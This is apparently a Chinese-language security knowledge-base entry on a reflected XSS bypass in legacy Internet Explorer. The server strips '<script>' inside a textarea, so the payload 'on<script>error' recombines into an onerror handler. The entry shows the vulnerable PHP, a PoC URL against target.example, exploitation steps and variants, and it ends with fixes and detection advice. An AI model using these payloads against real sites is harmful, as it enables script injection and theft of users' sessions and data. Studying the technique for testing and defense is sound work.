---
id: web-generic-xss-ie-xss-protection-textarea-script-strip-onerror-recombine
title: '<textarea> 内反射 + 服务端删 <script> + IE XSS 保护（X-XSS-Protection: 1）：payload <textarea><img src=1 on<script>error=alert(document.domain)> 被拼回 onerror= 在 IE 下执行'
type: scenario
domain: web
path: web/generic/xss
technique: ie-xss-protection-filter-textarea-script-strip-onerror-xss
tags:
- xss
- ie
- x-xss-protection
- xss-filter
- textarea
- filter-bypass
- event-handler
- reflected-xss
cve: []
severity: medium
confidence: low
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:00:44+08:00'
  notes: '已对照原文核对：textarea 回显、删 <script> 与 / 转 \/ 两条替换、X-XSS-Protection: 1 与 on<script>error 拼接 payload 均与原文一致；原文仅给结果截图未展开机制，复现需 IE'
url: /docs/web/generic/xss/web-generic-xss-ie-xss-protection-textarea-script-strip-onerror-recombine/
draft: false
kb_aliases:
- IE XSS 保护绕过
- X-XSS-Protection 1 绕过
- textarea XSS IE
- onerror 拼接 script
- on<script>error
- IE XSS 过滤器
---

## 一句话结论

服务端把输入回显在 `<textarea>` 里，并做 `str_replace("<script>", "", $input)` 与 `str_replace("/", "\\/", $input)` 两条替换（页面响应 `X-XSS-Protection: 1`）时：payload `<textarea><img src=1 on<script>error=alert(document.domain)>` 经删 `<script>` 后恰好拼成 `onerror=alert(document.domain)`，而 `/` 被转义使 `</textarea>` 闭合写不出来；原文在 IE 下配合 IE 的 XSS 保护（它会把认为有害的字符过滤掉）触发成功。

## 原理

- **页面代码（示意）**：
  ```php
  header("X-XSS-Protection: 1");
  // ...
  <textarea>
  <?php
  $input = str_replace("<script>", "", $_GET["input"]);   // Fix#001
  $input = str_replace("/", "\\/", $input);                // Fix#002
  echo $input;
  ?>
  </textarea>
  ```
  响应头还有 `X-Content-Type-Options: nosniff`、`X-FRAME-OPTIONS: DENY`。
- **两条过滤的用意**：删 `<script>` 拦直接脚本标签；把 `/` 换成 `\/` 拦 `</textarea><script>` 型闭合逃逸（闭合 textarea 需要 `/`）。
- **拼接**：输入中的 `<script>` 被删后，`on<script>error=` 变成 `onerror=`——`<img src=1 onerror=alert(document.domain)>`。
- **IE 的 XSS 保护**：`X-XSS-Protection: 1` 在 IE 下开启内置 XSS 过滤；原文称“在 IE 下，这个保护会把认为有害的字符过滤掉”——payload 借助这一处理与服务端替换配合，最终在 textarea 语境中以事件处理器被解析执行（原文仅给结果截图，未展开 IE 过滤器内部步骤；复现需在 IE 实测）。
- **为什么用 `<textarea>`**：`<textarea>` 内容是 RCDATA，普通注入的标签不会被执行；输入以 `<textarea>` 开头把载荷送进 textarea 上下文，再靠上述重组与 IE 过滤得到可执行节点。

## 触发条件

- 服务端把输入输出在 `<textarea>` 中，做了 `<script>`→空、`/`→`\/` 替换，且响应带 `X-XSS-Protection: 1`。
- 受害者使用 IE（带 XSS 过滤器的版本）。
- `input` 参数的值可原样到达（除上述两条替换外无其他编码）。

## 利用步骤

1. 观察回显：值在 `<textarea>` 内、`/` 被转义、`<script>` 被删。
2. 构造 `input=<textarea><img src=1 on<script>error=alert(document.domain)>`（URL 编码）。
3. 在 IE 下打开 `xss18.php?input=...`。
4. 看是否弹 `alert(document.domain)`；成功后换外带载荷。

## PoC

```text
http://target.example/xss18.php?input=%3Ctextarea%3E%3Cimg%20src=1%20on%3Cscript%3Eerror=alert(document.domain)%3E
```

经服务端过滤后回显（示意）：

```html
<textarea>
<textarea><img src=1 onerror=alert(document.domain)>
</textarea>
```

## 变体与关联

- 变体：凡“服务端删某个 token + 浏览器 XSS 过滤再删一次”的组合都可拼回合法事件串（如 `on<script>error`、`onl<script>oad`）；`/` 被转义时用不需要 `/` 的标签闭合/事件。
- 相关：`[[web-generic-xss-auditor-script-strip-identifier-rebuild-bypass]]`（Chrome XSS Auditor + script 删除的 `docuscriptment` 拼回）、`[[web-generic-xss-keyword-tag-split-blacklist-order]]`、`[[web-generic-xss-split-script-end-tag-across-params-filter-bypass]]`。
- 边界：现代浏览器已无 IE XSS 过滤；服务端改成实体编码、或过滤 `/` 之外的 `<`/`>` 时不成立；原文对 IE 内部处理只给截图，复现需 IE 环境验证。

## 检测与防御

- 修复：输出用 `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')`（不要放进 textarea 里再用黑名单）；不要用字符串替换做过滤。
- 停用过时的 `X-XSS-Protection`（IE 已弃用），使用 CSP。
- 检测：input 参数含 `<textarea>`、`on<script>error` 一类拼接串；响应中 textarea 内出现 `<img`。
